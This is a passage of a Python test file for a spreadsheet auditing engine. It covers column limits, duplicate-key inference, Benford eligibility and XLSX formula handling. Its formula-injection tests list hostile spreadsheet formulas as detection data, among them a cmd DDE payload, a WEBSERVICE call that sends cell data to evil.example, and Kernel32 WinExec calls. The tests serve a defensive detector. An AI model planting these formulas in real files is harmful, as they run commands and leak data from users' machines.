    types = {c.name: c.inferred_type for c in summary.columns}
    assert types["amount"] == "NUMERIC"
    assert types["invoice_date"] == "DATETIME"
    assert types["vendor_name"] == "CATEGORICAL"


def test_the_reference_ledger_with_explicit_keys_finds_the_same_partial_duplicate() -> None:
    outcome = audit_spreadsheet(
        SAMPLE_LEDGER.read_bytes(),
        "CSV",
        max_rows=100_000,
        is_demo=False,
        key_columns=["invoice_id", "vendor_code"],
    )

    assert outcome.metadata_summary.key_columns_used == ["invoice_id", "vendor_code"]
    assert [f.row_index for f in of_type(outcome, "DUPLICATE_PARTIAL")] == [64]


def test_repeated_runs_are_bit_for_bit_identical() -> None:
    first, second = golden(), golden()

    assert first == second
    assert json.dumps(first.metadata_summary.model_dump(mode="json")) == json.dumps(
        second.metadata_summary.model_dump(mode="json")
    )


# --- Review fixes: workbook dimensions, NA tokens, bounded memory -----------------------------


def with_dimension(content: bytes, ref: str) -> bytes:
    """Rewrite the first worksheet's declared <dimension> (writers can get it wrong)."""
    source = zipfile.ZipFile(io.BytesIO(content))
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as target:
        for item in source.infolist():
            data = source.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                data = re.sub(rb'<dimension ref="[^"]*"', f'<dimension ref="{ref}"'.encode(), data)
            target.writestr(item, data)
    return buffer.getvalue()


def ledger_xlsx(rows: int) -> bytes:
    return xlsx_bytes({"Data": [["id", "amount"], *([f"R{i}", i] for i in range(rows))]})


def test_a_stale_xlsx_dimension_does_not_truncate_the_sheet() -> None:
    outcome = audit_xlsx(with_dimension(ledger_xlsx(50), "A1:B3"))

    assert (outcome.row_count, outcome.column_count) == (50, 2)


def test_an_oversized_xlsx_dimension_does_not_pad_rows() -> None:
    started = time.perf_counter()

    outcome = audit_xlsx(with_dimension(ledger_xlsx(200), "A1:XFD2000"))

    assert (outcome.row_count, outcome.column_count) == (200, 2)
    assert time.perf_counter() - started < 5


@pytest.mark.parametrize(
    "token", ["N/A", "NA", "NULL", "null", "NaN", "nan", "#N/A", "None", "<NA>"]
)
def test_na_tokens_are_missing_values(token: str) -> None:
    outcome = audit(f"id,amount\nA,10\nB,{token}\nC,30\n")

    profile = outcome.metadata_summary.columns[1]
    assert profile.inferred_type == "NUMERIC"
    assert profile.missing_count == 1
    [missing] = of_type(outcome, "MISSING_VALUE")
    assert (missing.row_index, missing.column_name) == (3, "amount")


def test_na_tokens_in_headers_are_kept_as_names() -> None:
    assert audit("NA,amount\nA,1\n").metadata_summary.sanitized_headers == ["NA", "amount"]


def test_many_findings_are_audited_in_bounded_memory() -> None:
    # 5,000 rows x 40 columns, blank after the first row: 4,999 x 39 = 194,961 MISSING_VALUE
    # findings, of which 1,000 are kept.
    header = "id," + ",".join(f"c{i}" for i in range(39)) + "\n"
    first = "R0," + ",".join("x" for _ in range(39)) + "\n"
    rest = "".join(f"R{i}" + "," * 39 + "\n" for i in range(1, 5_000))
    tracemalloc.start()
    try:
        outcome = audit(header + first + rest)
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()

    assert outcome.total_anomalies == 4_999 * 39
    assert len(outcome.anomalies) == 1_000
    assert peak < 16 * 1024 * 1024  # about 5 MiB measured; 47 MiB before streaming


# --- Post-Phase 4 rulings (T029a) ---------------------------------------------------------------

# Ruling 1: tiered maximum column count, enforced while rows are read.


def wide_csv(columns: int, rows: int = 1) -> str:
    header = ",".join(f"c{i}" for i in range(columns))
    body = "".join(",".join("1" for _ in range(columns)) + "\n" for _ in range(rows))
    return header + "\n" + body


@pytest.mark.parametrize(
    ("is_demo", "message"),
    [
        (
            False,
            "Spreadsheet exceeds the maximum allowed column limit of 3 columns for standard "
            "accounts.",
        ),
        (
            True,
            "Spreadsheet exceeds the maximum allowed column limit of 3 columns for demo sessions.",
        ),
    ],
)
def test_a_table_over_the_column_limit_fails_with_a_tier_message(
    is_demo: bool, message: str
) -> None:
    with pytest.raises(SpreadsheetAuditError) as excinfo:
        audit_spreadsheet(wide_csv(4).encode(), "CSV", max_rows=10, max_columns=3, is_demo=is_demo)

    assert str(excinfo.value) == message


def test_a_table_exactly_at_the_column_limit_is_audited() -> None:
    outcome = audit_spreadsheet(
        wide_csv(3).encode(), "CSV", max_rows=10, max_columns=3, is_demo=False
    )

    assert outcome.column_count == 3


def test_a_data_row_wider_than_the_column_limit_fails() -> None:
    with pytest.raises(SpreadsheetAuditError, match="column limit of 2 columns"):
        audit_spreadsheet(
            b"id,amount\nA,1\nB,2,3\n", "CSV", max_rows=10, max_columns=2, is_demo=False
        )


def test_trailing_blank_cells_do_not_count_toward_the_column_limit() -> None:
    outcome = audit_spreadsheet(
        b"id,amount,,,\nA,1,,,\n", "CSV", max_rows=10, max_columns=2, is_demo=False
    )

    assert outcome.column_count == 2


def test_the_column_limit_defaults_to_100_columns() -> None:
    assert audit(wide_csv(100)).column_count == 100
    with pytest.raises(SpreadsheetAuditError, match="limit of 100 columns for standard accounts"):
        audit(wide_csv(101))


def test_the_column_limit_message_groups_thousands() -> None:
    with pytest.raises(SpreadsheetAuditError, match="limit of 1,000 columns for demo sessions"):
        audit_spreadsheet(
            wide_csv(1_001).encode(), "CSV", max_rows=10, max_columns=1_000, is_demo=True
        )


def test_a_very_wide_csv_fails_before_columns_are_profiled() -> None:
    # Reviewer C1: 200,000 columns x 1 row in under 2 MiB peaked around 2.4 GiB.
    content = wide_csv(200_000).encode()
    tracemalloc.start()
    try:
        with pytest.raises(SpreadsheetAuditError, match="column limit of 100 columns"):
            audit_spreadsheet(content, "CSV", max_rows=100_000, max_columns=100, is_demo=False)
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()

    assert peak < 64 * 1024 * 1024


def test_a_stray_xlsx_cell_at_column_xfd_fails_the_column_limit() -> None:
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["id", "amount"])
    sheet.append(["A", 1])
    sheet["XFD2"] = "stray"
    buffer = io.BytesIO()
    workbook.save(buffer)
    started = time.perf_counter()

    with pytest.raises(SpreadsheetAuditError, match="column limit of 100 columns"):
        audit_xlsx(buffer.getvalue())

    assert time.perf_counter() - started < 5


# Ruling 2: inferred partial-duplicate keys exclude temporal, DATETIME, BOOLEAN and EMPTY columns.


def test_a_rebilled_invoice_with_a_new_date_is_a_partial_duplicate() -> None:
    outcome = audit(
        "invoice_id,invoice_date,vendor,amount\nI1,2026-07-01,Acme,10\nI1,2026-08-01,Acme,10\n"
    )

    assert outcome.metadata_summary.key_columns_used == ["invoice_id"]
    [partial] = of_type(outcome, "DUPLICATE_PARTIAL")
    assert partial.row_index == 3


@pytest.mark.parametrize(
    "header",
    [
        "txn_date",
        "ref_time",
        "txn_dt",
        "created_ref",
        "updated_id",
        "id_timestamp",
        "posted_ref",
        "due_no",
        "account_period",
        "po_year",
        "Invoice Month",
        "id_day",
        "InvoiceDate",
    ],
)
def test_identifier_headers_with_a_temporal_token_are_not_inferred_keys(header: str) -> None:
    outcome = audit(f"{header},invoice_id,amount\nX1,I1,10\nX2,I1,20\n")

    assert outcome.metadata_summary.key_columns_used == ["invoice_id"]


@pytest.mark.parametrize(
    ("header", "values", "inferred_type"),
    [
        pytest.param("ref_stamp", ["2026-07-01", "2026-07-02"], "DATETIME", id="datetime"),
        pytest.param("ref_flag", ["true", "false"], "BOOLEAN", id="boolean"),
        pytest.param("ref_code", ["", ""], "EMPTY", id="empty"),
    ],
)
def test_datetime_boolean_and_empty_columns_are_not_inferred_keys(
    header: str, values: list[str], inferred_type: str
) -> None:
    outcome = audit(f"{header},invoice_id,amount\n{values[0]},I1,10\n{values[1]},I1,20\n")

    types = {c.name: c.inferred_type for c in outcome.metadata_summary.columns}
    assert types[header] == inferred_type
    assert outcome.metadata_summary.key_columns_used == ["invoice_id"]
    assert [f.row_index for f in of_type(outcome, "DUPLICATE_PARTIAL")] == [3]


def test_without_identifier_columns_there_is_no_fallback_key() -> None:
    # No "non-float" fallback: whole-number and text columns without id tokens are not keys.
    outcome = audit(
        "vendor,quantity,posted_date,amount\nAcme,3,2026-07-01,10\nAcme,3,2026-07-01,20\n"
    )

    assert outcome.metadata_summary.key_columns_used == []
    assert of_type(outcome, "DUPLICATE_PARTIAL") == []


def test_caller_key_columns_may_still_name_temporal_columns() -> None:
    outcome = audit(
        "invoice_id,invoice_date,amount\nI1,2026-07-01,10\nI2,2026-07-01,20\n",
        key_columns=["invoice_date"],
    )

    assert outcome.metadata_summary.key_columns_used == ["invoice_date"]
    assert [f.row_index for f in of_type(outcome, "DUPLICATE_PARTIAL")] == [3]


# Ruling 3: Benford is not run on identifier/temporal columns or arithmetic sequences.


def assert_benford_suppressed(outcome: AuditOutcome, sample_size: int) -> None:
    [analysis] = outcome.metadata_summary.benford_analyses
    assert analysis.eligible is False
    assert analysis.status == "INSUFFICIENT_SAMPLE_SIZE"
    assert (analysis.chi_square, analysis.p_value, analysis.conforms) == (None, None, None)
    assert analysis.sample_size == sample_size
    assert of_type(outcome, "BENFORD_VIOLATION") == []


@pytest.mark.parametrize(
    "header",
    ["invoice_id", "vendor_code", "Account No", "txn_number", "year", "period", "posted"],
)
def test_identifier_and_temporal_columns_are_not_benford_eligible(header: str) -> None:
    outcome = audit(column_csv(header, benford_values(BENFORD_HIGH)))

    assert_benford_suppressed(outcome, 100)


def test_an_increasing_arithmetic_sequence_is_not_benford_eligible() -> None:
    outcome = audit(column_csv("amount", range(1000, 1100)))

    assert_benford_suppressed(outcome, 100)


def test_a_decreasing_arithmetic_sequence_is_not_benford_eligible() -> None:
    outcome = audit(column_csv("amount", range(2000, 1000, -10)))

    assert_benford_suppressed(outcome, 100)


def test_a_shuffled_arithmetic_sequence_of_unique_values_is_not_benford_eligible() -> None:
    values = [1000 + 7 * ((i * 37) % 100) for i in range(100)]  # a permutation of the steps
    assert len(set(values)) == 100

    outcome = audit(column_csv("amount", values))

    assert_benford_suppressed(outcome, 100)


def test_a_shuffled_sequence_with_many_repeats_is_still_benford_eligible() -> None:
    # Unique ratio 0.5 < 0.9, and the row order is not an arithmetic sequence.
    values = [1000 + ((i * 37) % 50) for i in range(100)]

    [analysis] = audit(column_csv("amount", values)).metadata_summary.benford_analyses

    assert analysis.eligible is True
    assert analysis.status == "VIOLATION"


def test_a_constant_column_is_not_treated_as_a_sequence() -> None:
    [analysis] = audit(column_csv("amount", [5] * 40)).metadata_summary.benford_analyses

    assert analysis.eligible is True


def test_the_sequence_check_ignores_non_positive_values() -> None:
    # The Benford sample is the positive values; zeros between them do not break the sequence.
    values: list[object] = [v for n in range(1000, 1040) for v in (n, 0)]

    outcome = audit(column_csv("amount", values))

    assert_benford_suppressed(outcome, 40)


# Ruling 4: XLSX keeps benign formulas (cached values) and flags only dangerous ones.


def with_cached_values(content: bytes, cached: dict[str, str]) -> bytes:
    """Store a cached result in formula cells, as Excel does on save (openpyxl writes none)."""
    source = zipfile.ZipFile(io.BytesIO(content))
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as target:
        for item in source.infolist():
            data = source.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                for ref, value in cached.items():
                    data, replaced = re.subn(
                        rf'(<c r="{ref}"[^>]*>\s*<f[^>]*>[^<]*</f>\s*)<v\s*/>'.encode(),
                        rb"\1<v>" + value.encode() + b"</v>",
                        data,
                    )
                    assert replaced == 1, ref
            target.writestr(item, data)
    return buffer.getvalue()


def test_benign_xlsx_formulas_use_their_cached_values() -> None:
    content = xlsx_bytes(
        {
            "Data": [
                ["quantity", "price", "total"],
                [2, 10, "=A2*B2"],
                [3, 10, "=A3*B3"],
                [4, 10, "=SUM(A4:B4)*B4/1.4"],
            ]
        }
    )
    content = with_cached_values(content, {"C2": "20", "C3": "30", "C4": "40"})

    outcome = audit_xlsx(content)

    assert of_type(outcome, "FORMULA_INJECTION") == []
    total = outcome.metadata_summary.columns[2]
    assert total.inferred_type == "NUMERIC"
    assert total.non_null_count == 3
    assert total.mean == pytest.approx(30.0)


def test_benign_xlsx_formulas_without_a_cached_value_are_plain_text() -> None:
    content = xlsx_bytes({"Data": [["amount", "note"], [1, "=SUM(A1:A2)"], [2, "ok"]]})

    outcome = audit_xlsx(content)

    assert of_type(outcome, "FORMULA_INJECTION") == []
    assert of_type(outcome, "MISSING_VALUE") == []
    note = outcome.metadata_summary.columns[1]
    assert (note.inferred_type, note.non_null_count, note.missing_count) == ("CATEGORICAL", 2, 0)


def test_cross_sheet_references_are_benign_xlsx_formulas() -> None:
    content = xlsx_bytes({"Data": [["amount", "rate"], [1, "=Rates!B4"], [2, "='Q1 Ledger'!C7*2"]]})

    assert of_type(audit_xlsx(content), "FORMULA_INJECTION") == []


@pytest.mark.parametrize(
    "formula",
    [
        "=cmd|' /C calc'!A0",
        '=WEBSERVICE("https://evil.example/?d="&A1)',
        '=HYPERLINK("https://evil.example","Click")',
        '=FILTERXML(A1,"//a")',
        '=CALL("Kernel32","WinExec","JCJ","calc",0)',
        '=REGISTER.ID("Kernel32","WinExec")',
        '=EXEC("calc")',
        '=SYSTEM("calc")',
        '=SHELL("calc")',
        '=RTD("prog.id",,"topic")',
        '=INFO("directory")',
        "=[1]Sheet1!A1",
    ],
)
def test_dangerous_xlsx_formulas_are_critical_findings_even_with_a_cached_value(
    formula: str,
) -> None:
    content = xlsx_bytes({"Data": [["amount", "note"], [1, formula], [2, "ok"]]})
    content = with_cached_values(content, {"B2": "0"})

    [finding] = of_type(audit_xlsx(content), "FORMULA_INJECTION")

    assert (finding.row_index, finding.column_name, finding.severity) == (2, "note", "CRITICAL")
    assert finding.observed_value == "'" + formula


@pytest.mark.parametrize("text", ["+cmd|' /C calc'!A0", "@SUM(A1:A9)", "-2+3", "  @HYPERLINK(x)"])
def test_xlsx_text_cells_with_a_non_equals_trigger_are_critical_findings(text: str) -> None:
    content = xlsx_bytes({"Data": [["amount", "note"], [1, text], [2, "ok"]]})

    [finding] = of_type(audit_xlsx(content), "FORMULA_INJECTION")

    assert (finding.row_index, finding.column_name) == (2, "note")
    assert finding.observed_value == "'" + text


def equals_text_xlsx(text: str) -> bytes:
    """A workbook whose B2 is a text cell (not a formula) that starts with `=`."""
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["amount", "note"])
    sheet.append([1, None])
    sheet.append([2, "ok"])
    sheet["B2"] = text
    sheet["B2"].data_type = "s"
    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


def test_an_xlsx_text_cell_starting_with_equals_is_flagged_only_when_dangerous() -> None:
    assert of_type(audit_xlsx(equals_text_xlsx("=1+1")), "FORMULA_INJECTION") == []
    [finding] = of_type(audit_xlsx(equals_text_xlsx("=cmd|' /C calc'!A0")), "FORMULA_INJECTION")
    assert finding.observed_value == "'=cmd|' /C calc'!A0"


def test_xlsx_signed_number_text_is_not_a_finding() -> None:
    content = xlsx_bytes({"Data": [["id", "amount"], ["A", "-125.50"], ["B", "- 80"], ["C", "-"]]})

    assert of_type(audit_xlsx(content), "FORMULA_INJECTION") == []


def test_csv_formulas_stay_critical_findings_even_when_benign_in_excel() -> None:
    outcome = audit("id,total\nA,=SUM(A1:A2)\nB,=A2*B2\n")

    findings = of_type(outcome, "FORMULA_INJECTION")
    assert [(f.row_index, f.severity) for f in findings] == [(2, "CRITICAL"), (3, "CRITICAL")]


# Ruling 6: CSV delimiter sniffing (`,`, `;`, tab) with a comma fallback.


@pytest.mark.parametrize("delimiter", [";", "\t"])
def test_semicolon_and_tab_separated_csv_files_are_split_into_columns(delimiter: str) -> None:
    rows = [["invoice_id", "vendor", "amount"], ["I1", "Acme", "10"], ["I2", "Globex", "20"]]
    text = "".join(delimiter.join(row) + "\n" for row in rows)

    outcome = audit(text)

    assert outcome.metadata_summary.sanitized_headers == ["invoice_id", "vendor", "amount"]
    assert outcome.column_count == 3
    assert outcome.metadata_summary.columns[2].inferred_type == "NUMERIC"


def test_semicolon_csv_keeps_commas_inside_values() -> None:
    outcome = audit('vendor;note\nAcme;"red, blue"\nGlobex;green, yellow\n')

    assert outcome.metadata_summary.sanitized_headers == ["vendor", "note"]
    assert outcome.metadata_summary.columns[1].unique_count == 2


def test_a_single_column_csv_falls_back_to_commas() -> None:
    outcome = audit("amount\n10\n20\n30\n")

    assert (outcome.column_count, outcome.row_count) == (1, 3)


def test_quoted_fields_after_the_sniffed_sample_keep_excel_quoting() -> None:
    # The first 4 KiB have no quotes; csv.Sniffer would then turn off doubled-quote escapes.
    text = "id,note\n" + "".join(f"R{i},plain\n" for i in range(600)) + 'Z,"He said ""hi"", ok"\n'

    outcome = audit(text)

    assert outcome.column_count == 2
    note = outcome.metadata_summary.columns[1]
    assert note.unique_count == 2  # "plain" and 'He said "hi", ok'


# --- Post-T029b review fixes ---------------------------------------------------------------------


def count_workbook_reads(monkeypatch: pytest.MonkeyPatch) -> list[bool]:
    """Record every sheet the engine reads: False for the formula view, True for the cached one."""
    reads: list[bool] = []
    read = LedgerWorkbook.rows

    def rows(self: LedgerWorkbook, sheet: LedgerSheet, *, cached: bool) -> Any:
        reads.append(cached)
        return read(self, sheet, cached=cached)

    monkeypatch.setattr(LedgerWorkbook, "rows", rows)
    return reads


def test_a_workbook_without_formulas_is_read_once(monkeypatch: pytest.MonkeyPatch) -> None:
    # Reviewer: the cached-value pass doubled the parse time of every workbook (100k x 25 went
    # from 16.9 s to 31.4 s) although most exports contain no formulas at all.
    reads = count_workbook_reads(monkeypatch)
    content = xlsx_bytes({"Data": [["id", "amount"], ["A", 1], ["B", 2]]})

    outcome = audit_xlsx(content)

    assert reads == [False]
    assert (outcome.row_count, outcome.column_count) == (2, 2)


def test_a_workbook_with_formulas_is_also_read_for_cached_values(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    reads = count_workbook_reads(monkeypatch)
    content = xlsx_bytes({"Data": [["quantity", "total"], [2, "=A2*10"], [3, "=A3*10"]]})
    content = with_cached_values(content, {"B2": "20", "B3": "30"})

    total = audit_xlsx(content).metadata_summary.columns[1]

    assert reads == [False, True]
    assert total.inferred_type == "NUMERIC"
    assert total.mean == pytest.approx(25.0)


def with_prefixed_namespace(content: bytes) -> bytes:
    """Rewrite sheet1 so every element carries an `x:` prefix, as some exporters write it."""
    source = zipfile.ZipFile(io.BytesIO(content))
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as target:
        for item in source.infolist():
            data = source.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                data = re.sub(rb"<(/?)([A-Za-z])", rb"<\1x:\2", data)
                data = data.replace(b'<x:worksheet xmlns="', b'<x:worksheet xmlns:x="', 1)
            target.writestr(item, data)
    return buffer.getvalue()


def test_prefixed_formula_elements_are_found_and_use_their_cached_values() -> None:
    content = xlsx_bytes({"Data": [["quantity", "total"], [2, "=A2*10"], [3, "=A3*10"]]})
    content = with_prefixed_namespace(with_cached_values(content, {"B2": "20", "B3": "30"}))
    assert b"<x:f>" in zipfile.ZipFile(io.BytesIO(content)).read("xl/worksheets/sheet1.xml")

    outcome = audit_xlsx(content)

    total = outcome.metadata_summary.columns[1]
    assert total.inferred_type == "NUMERIC"
    assert total.mean == pytest.approx(25.0)
    assert of_type(outcome, "FORMULA_INJECTION") == []


def test_a_dangerous_formula_is_flagged_in_a_workbook_read_once() -> None:
    content = xlsx_bytes({"Data": [["amount", "note"], [1, '=WEBSERVICE("x")'], [2, "ok"]]})

    [finding] = of_type(audit_xlsx(content), "FORMULA_INJECTION")

    assert finding.observed_value == '\'=WEBSERVICE("x")'


@pytest.mark.parametrize(
    "far_cell",
    [pytest.param(None, id="styled-without-value"), pytest.param(" ", id="blank-text")],
)
def test_blank_cells_far_right_are_not_audited_position_by_position(
    monkeypatch: pytest.MonkeyPatch, far_cell: str | None
) -> None:
    # Reviewer: a value-less styled cell at XFD pads every row to 16,384 cells, and each one
    # went through `_xlsx_cell`; 100k such rows fit in 2 MB and took about 3 minutes.
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["id", "amount"])
    rows = 50
    for n in range(rows):
        sheet.append([f"R{n}", n])
        sheet.cell(row=n + 2, column=16_384, value=far_cell).font = Font(bold=True)
    buffer = io.BytesIO()
    workbook.save(buffer)
    calls = 0
    real_xlsx_cell = statistical_engine._xlsx_cell

    def counting_xlsx_cell(written: object, cached: object, texts: Any) -> object:
        nonlocal calls
        calls += 1
        return real_xlsx_cell(written, cached, texts)

    monkeypatch.setattr(statistical_engine, "_xlsx_cell", counting_xlsx_cell)

    outcome = audit_xlsx(buffer.getvalue())

    assert (outcome.row_count, outcome.column_count) == (rows, 2)
    assert calls <= (rows + 1) * 101


def test_a_valued_cell_just_past_the_column_limit_fails() -> None:
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["id", "amount"])
    sheet.append(["A", 1])
    sheet.cell(row=2, column=101, value="stray")
    sheet.cell(row=2, column=16_384).font = Font(bold=True)
    buffer = io.BytesIO()
    workbook.save(buffer)

    with pytest.raises(SpreadsheetAuditError, match="column limit of 100 columns"):
        audit_xlsx(buffer.getvalue())


def test_a_constant_column_with_float_noise_is_not_treated_as_a_sequence() -> None:
    # Reviewer: np.allclose's default atol made a 4e-15 first step look like a sequence.
    values = ["30.000000000000004"] + ["30"] * 39

    [analysis] = audit(column_csv("amount", values)).metadata_summary.benford_analyses

    assert analysis.eligible is True


def test_array_formulas_are_classified_by_their_text() -> None:
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["amount", "total", "note"])
    sheet.append([1, None, None])
    sheet.append([2, None, "ok"])
    sheet["B2"] = ArrayFormula("B2", "=SUM(A2:A3)")
    sheet["C2"] = ArrayFormula("C2", '=WEBSERVICE("x")')
    buffer = io.BytesIO()
    workbook.save(buffer)

    [finding] = of_type(audit_xlsx(buffer.getvalue()), "FORMULA_INJECTION")

    assert (finding.row_index, finding.column_name) == (2, "note")


# --- Feature 005 (T015): Feature 002 hardening ---------------------------------------------------

# (1) XLSX: a formula whose cached result is an empty string is a missing value.


def with_empty_string_results(content: bytes, refs: Sequence[str]) -> bytes:
    """Mark formula cells as Excel does for an empty-string result: `t="str"` and `<v></v>`."""
    source = zipfile.ZipFile(io.BytesIO(content))
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as target:
        for item in source.infolist():
            data = source.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                for ref in refs:
                    data, replaced = re.subn(
                        rf'<c r="{ref}"([^>]*)>(\s*<f[^>]*>[^<]*</f>\s*)<v\s*/>'.encode(),
                        rf'<c r="{ref}" t="str"\1>\2<v></v>'.encode(),
                        data,
                    )
                    assert replaced == 1, ref
            target.writestr(item, data)
    return buffer.getvalue()


def net_amount_xlsx() -> bytes:
    content = xlsx_bytes(
        {
            "Data": [
                ["amount", "net"],
                [10, '=IF(A2>0,A2,"")'],
                [-5, '=IF(A3>0,A3,"")'],
                [30, '=IF(A4>0,A4,"")'],
                [40, '=IF(A5>0,A5,"")'],
            ]
        }
    )
    content = with_cached_values(content, {"B2": "10", "B4": "30", "B5": "40"})
    return with_empty_string_results(content, ["B3"])


def test_an_empty_string_formula_result_is_a_missing_value() -> None:
    outcome = audit_xlsx(net_amount_xlsx())

    assert of_type(outcome, "FORMULA_INJECTION") == []
    net = outcome.metadata_summary.columns[1]
    assert (net.inferred_type, net.non_null_count, net.missing_count) == ("NUMERIC", 3, 1)
    assert net.mean == pytest.approx(80 / 3)
    [missing] = of_type(outcome, "MISSING_VALUE")
    assert (missing.row_index, missing.column_name) == (3, "net")


def test_empty_string_results_are_found_with_prefixed_namespaces() -> None:
    outcome = audit_xlsx(with_prefixed_namespace(net_amount_xlsx()))

    net = outcome.metadata_summary.columns[1]
    assert (net.inferred_type, net.missing_count) == ("NUMERIC", 1)


def test_empty_string_results_are_matched_on_the_sheet_that_is_audited() -> None:
    # The first sheet is hidden; the audited sheet's own XML part decides which cells are empty.
    workbook = Workbook()
    hidden = workbook.active
    hidden.title = "Hidden"
    hidden.append(["x"])
    hidden.append([1])
    hidden.sheet_state = "hidden"
    data = workbook.create_sheet("Data")
    for row in [["amount", "net"], [10, "=A2"], [-5, '=IF(A3>0,A3,"")'], [30, "=A4"]]:
        data.append(row)
    buffer = io.BytesIO()
    workbook.save(buffer)
    content = buffer.getvalue()
    source = zipfile.ZipFile(io.BytesIO(content))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as target:
        for item in source.infolist():
            part = source.read(item.filename)
            if item.filename == "xl/worksheets/sheet2.xml":
                part = part.replace(b'<c r="B2"><f>A2</f><v />', b'<c r="B2"><f>A2</f><v>10</v>')
                part = part.replace(b'<c r="B4"><f>A4</f><v />', b'<c r="B4"><f>A4</f><v>30</v>')
                part = re.sub(
                    rb'<c r="B3">(<f>[^<]*</f>)<v />', rb'<c r="B3" t="str">\1<v></v>', part
                )
            target.writestr(item, part)

    outcome = audit_xlsx(out.getvalue())

    net = outcome.metadata_summary.columns[1]
    assert (net.inferred_type, net.non_null_count, net.missing_count) == ("NUMERIC", 2, 1)


def test_a_dangerous_formula_with_an_empty_string_result_is_still_critical() -> None:
    content = xlsx_bytes({"Data": [["amount", "note"], [1, '=WEBSERVICE("x")'], [2, "ok"]]})
    content = with_empty_string_results(content, ["B2"])

    [finding] = of_type(audit_xlsx(content), "FORMULA_INJECTION")

    assert (finding.row_index, finding.column_name, finding.severity) == (2, "note", "CRITICAL")


# (2) Benford: more identifier tokens, and sequences with a few gaps.


@pytest.mark.parametrize("header", ["voucher", "check", "seq", "line", "Voucher", "Line Item"])
def test_voucher_check_seq_and_line_columns_are_not_benford_eligible(header: str) -> None:
    outcome = audit(column_csv(header, benford_values(BENFORD_HIGH)))

    assert_benford_suppressed(outcome, 100)


@pytest.mark.parametrize("header", ["voucher", "check", "seq", "line"])
def test_the_new_identifier_tokens_are_identifier_tokens(header: str) -> None:
    assert header in statistical_engine.IDENTIFIER_TOKENS


# Feature 006 (US1): a monetary header is Benford-tested even with an entity/state token in it.

MONETARY_ENTITY_HEADERS = [
    "invoice_amount",
    "amount_due",
    "account_balance",
    "check_amount",
    "voucher_total",
    "transaction_amount",
    "posted_amount",
]


@pytest.mark.parametrize("header", MONETARY_ENTITY_HEADERS)
def test_monetary_columns_with_an_entity_or_state_token_are_benford_eligible(header: str) -> None:
    [analysis] = audit(
        column_csv(header, benford_values(BENFORD_HIGH))
    ).metadata_summary.benford_analyses

    assert analysis.eligible is True
    assert analysis.status == "VIOLATION"


@pytest.mark.parametrize(
    "header",
    [
        "invoice_id",
        "invoice_number",
        "account_no",
        "due_date",
        "amount_date",
        "invoice_amount_id",
        "payment_year",
        "check_num",
        "voucher",
    ],
)
def test_identifier_and_temporal_headers_stay_benford_ineligible(header: str) -> None:
    outcome = audit(column_csv(header, benford_values(BENFORD_HIGH)))

    assert_benford_suppressed(outcome, 100)


@pytest.mark.parametrize("header", ["invoice_amount", "amount_due"])
def test_a_monetary_arithmetic_sequence_is_still_not_benford_eligible(header: str) -> None:
    outcome = audit(column_csv(header, range(1000, 1100)))

    assert_benford_suppressed(outcome, 100)


def test_a_monetary_column_below_the_sample_size_is_still_not_benford_eligible() -> None:
    values = benford_values(BENFORD_HIGH)[: statistical_engine.BENFORD_MIN_SAMPLE_SIZE - 1]
    size = len(values)

    assert_benford_suppressed(audit(column_csv("invoice_amount", values)), size)


def test_the_monetary_token_sets_have_one_definition() -> None:
    assert executive_report_service.MONETARY_TOKENS is statistical_engine.MONETARY_TOKENS
    assert (
        executive_report_service.MONETARY_EXCLUSION_TOKENS
        is statistical_engine.MONETARY_EXCLUSION_TOKENS
    )


def shuffled(values: list[int]) -> list[int]:
    """A fixed permutation, so neither the row order nor its reverse is a sequence."""
    size = len(values)
    step = next(s for s in range(37, size) if math.gcd(s, size) == 1)
    return [values[(i * step) % size] for i in range(size)]


def gapped_sequence(irregular_steps: int, size: int = 100) -> list[int]:
    """`size` unique values with step 7, except `irregular_steps` steps of 11."""
    steps = [11] * irregular_steps + [7] * (size - 1 - irregular_steps)
    values = [1000]
    for step in steps:
        values.append(values[-1] + step)
    return values


def test_a_filtered_id_range_missing_one_value_is_not_benford_eligible() -> None:
    # 5000..5199 without 5100: 197 of 198 sorted steps equal the modal step of 1.
    values = shuffled([v for v in range(5000, 5200) if v != 5100])

    outcome = audit(column_csv("amount", values))

    assert_benford_suppressed(outcome, 199)


def test_a_sequence_where_95_percent_of_steps_are_modal_is_not_benford_eligible() -> None:
    # 4 irregular steps of 99: 95 / 99 = 96.0% equal the modal step.
    outcome = audit(column_csv("amount", shuffled(gapped_sequence(4))))

    assert_benford_suppressed(outcome, 100)


def test_a_sequence_where_fewer_than_95_percent_of_steps_are_modal_is_benford_eligible() -> None:
    # 5 irregular steps of 99: 94 / 99 = 94.9% equal the modal step.
    [analysis] = audit(
        column_csv("amount", shuffled(gapped_sequence(5)))
    ).metadata_summary.benford_analyses

    assert analysis.eligible is True


def test_a_near_sequence_of_cents_is_matched_despite_float_noise() -> None:
    # Steps of 0.01 differ in their last bits once parsed as floats.
    values = [f"{100 + 0.01 * i:.2f}" for i in range(60) if i != 30]

    outcome = audit(column_csv("amount", values))

    assert_benford_suppressed(outcome, 59)


def test_a_near_sequence_with_many_repeats_is_still_benford_eligible() -> None:
    # Unique ratio 0.5 < 0.9: the sorted-value check does not apply.
    values = [v for v in range(5000, 5051) if v != 5025 for _ in range(2)]

    [analysis] = audit(column_csv("amount", shuffled(values))).metadata_summary.benford_analyses

    assert analysis.eligible is True


# (3) XLSX: a command word in a string literal is benign; IMAGE and REGISTER are not.


def test_a_quoted_command_word_in_a_benign_xlsx_formula_uses_its_cached_value() -> None:
    content = xlsx_bytes(
        {
            "Data": [
                ["amount", "rate"],
